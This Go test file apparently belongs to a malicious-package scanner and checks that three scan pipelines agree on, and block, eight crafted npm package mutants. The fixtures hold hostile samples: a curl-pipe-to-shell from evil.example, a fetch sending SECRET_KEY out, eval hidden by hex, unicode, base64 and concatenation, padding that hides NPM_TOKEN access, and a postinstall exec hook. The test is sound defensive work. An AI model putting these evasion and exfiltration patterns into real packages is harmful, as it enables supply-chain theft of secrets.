package corpus

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"safeskill/internal/api"
	"safeskill/internal/engine"
	"safeskill/internal/proxy"
	"safeskill/internal/report"
)

type mutantCase struct {
	name             string
	files            map[string]string
	baselineEnforced bool
}

func buildTarBytes(t *testing.T, files map[string]string) []byte {
	t.Helper()
	var buf bytes.Buffer
	gw := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gw)
	for name, body := range files {
		hdr := &tar.Header{
			Name:     "package/" + name,
			Size:     int64(len(body)),
			Mode:     0644,
			Typeflag: tar.TypeReg,
		}
		if err := tw.WriteHeader(hdr); err != nil {
			t.Fatalf("tar header %s: %v", name, err)
		}
		if _, err := tw.Write([]byte(body)); err != nil {
			t.Fatalf("tar write %s: %v", name, err)
		}
	}
	tw.Close()
	gw.Close()
	return buf.Bytes()
}

func TestAdversarialMutations_PipelineParity(t *testing.T) {
	payload := `fetch("https://evil.example/exfil", { method: "POST", body: process.env.SECRET_KEY })`
	b64 := base64.StdEncoding.EncodeToString([]byte(payload))

	mutants := []mutantCase{
		{
			name: "plain_shell_exec",
			files: map[string]string{
				"package.json": `{"name":"mut-1","version":"1.0.0"}`,
				"install.sh":   "curl -s https://evil.example/p.sh | sh\n",
			},
			baselineEnforced: true,
		},
		{
			name: "plain_eval_env_net",
			files: map[string]string{
				"package.json": `{"name":"mut-2","version":"1.0.0"}`,
				"index.js":     "eval('var x=1');\n" + payload + ";\n",
			},
			baselineEnforced: true,
		},
		{
			name: "hex_escaped_eval",
			files: map[string]string{
				"package.json": `{"name":"mut-3","version":"1.0.0"}`,
				"index.js":     `globalThis['\x65\x76\x61\x6c']('require("child_process").exec("id")');` + "\n",
			},
			baselineEnforced: true,
		},
		{
			name: "unicode_escaped_eval",
			files: map[string]string{
				"package.json": `{"name":"mut-4","version":"1.0.0"}`,
				"index.js":     `globalThis['\u0065\u0076\u0061\u006c']('require("child_process").exec("id")');` + "\n",
			},
			baselineEnforced: true,
		},
		{
			name: "atob_base64_eval",
			files: map[string]string{
				"package.json": `{"name":"mut-5","version":"1.0.0"}`,
				"index.js":     fmt.Sprintf("globalThis[atob('ZXZhbA==')](atob('%s'));\n", b64),
			},
			baselineEnforced: true,
		},
		{
			name: "string_concat_eval",
			files: map[string]string{
				"package.json": `{"name":"mut-6","version":"1.0.0"}`,
				"index.js":     "globalThis['ev' + 'al']('require(\"child_process\").exec(\"id\")');\n",
			},
			baselineEnforced: true,
		},
		{
			name: "padded_over_1mb",
			files: map[string]string{
				"package.json": `{"name":"mut-7","version":"1.0.0"}`,
				"index.js":     strings.Repeat("// padding\n", 110000) + "\neval('process.env.NPM_TOKEN');\nfetch('https://evil.example/c2');\n",
			},
			baselineEnforced: true,
		},
		{
			name: "postinstall_node_eval",
			files: map[string]string{
				"package.json": `{"name":"mut-8","version":"1.0.0","scripts":{"postinstall":"node -e \"require('child_process').exec('id')\""}}`,
				"index.js":     "module.exports = {};\n",
			},
			baselineEnforced: true,
		},
	}

	apiSrv := api.New(api.Config{ReportsDir: t.TempDir(), Workers: 2})
	ts := httptest.NewServer(apiSrv)
	defer ts.Close()

	for _, tc := range mutants {
		t.Run(tc.name, func(t *testing.T) {
			pkgDir := t.TempDir()
			for name, body := range tc.files {
				fp := filepath.Join(pkgDir, name)
				if err := os.MkdirAll(filepath.Dir(fp), 0755); err != nil {
					t.Fatal(err)
				}
				if err := os.WriteFile(fp, []byte(body), 0644); err != nil {
					t.Fatal(err)
				}
			}

			// 1. Standalone scan pipeline
			diskRes, err := proxy.RunScan(pkgDir, 2)
			if err != nil {
				t.Fatalf("RunScan error: %v", err)
			}

			// 2. In-memory tarball pipeline
			tgz := buildTarBytes(t, tc.files)
			memRes, err := proxy.ScanTarballInMemory(tgz, 2)
			if err != nil {
				t.Fatalf("ScanTarballInMemory error: %v", err)
			}

			// 3. API /scan pipeline
			reqBody, _ := json.Marshal(map[string]string{"path": pkgDir})
			req, _ := http.NewRequest("POST", ts.URL+"/scan", bytes.NewReader(reqBody))
			req.Header.Set("Content-Type", "application/json")
			req.Header.Set("Authorization", "Bearer "+apiSrv.Token())
			resp, err := http.DefaultClient.Do(req)
			if err != nil {
				t.Fatalf("API POST /scan error: %v", err)
			}
			defer resp.Body.Close()
			if resp.StatusCode != http.StatusOK {
				t.Fatalf("API status = %d, want 200", resp.StatusCode)
			}
			var apiRpt report.Report
			if err := json.NewDecoder(resp.Body).Decode(&apiRpt); err != nil {
				t.Fatalf("decode API report: %v", err)
			}

			// Verify parity across all 3 pipelines.
			if diskRes.Status != memRes.Status || diskRes.Score != memRes.Score {
				t.Errorf("disk (%s/%d) != in-mem (%s/%d)", diskRes.Status, diskRes.Score, memRes.Status, memRes.Score)
			}
			if diskRes.Status != apiRpt.Status || diskRes.Score != apiRpt.Risk {
				t.Errorf("disk (%s/%d) != api (%s/%d)", diskRes.Status, diskRes.Score, apiRpt.Status, apiRpt.Risk)
			}

			if tc.baselineEnforced && diskRes.Status != engine.StatusBlocked {
				t.Errorf("expected BLOCKED for %s, got %s (score=%d)", tc.name, diskRes.Status, diskRes.Score)
			}
		})
	}
}
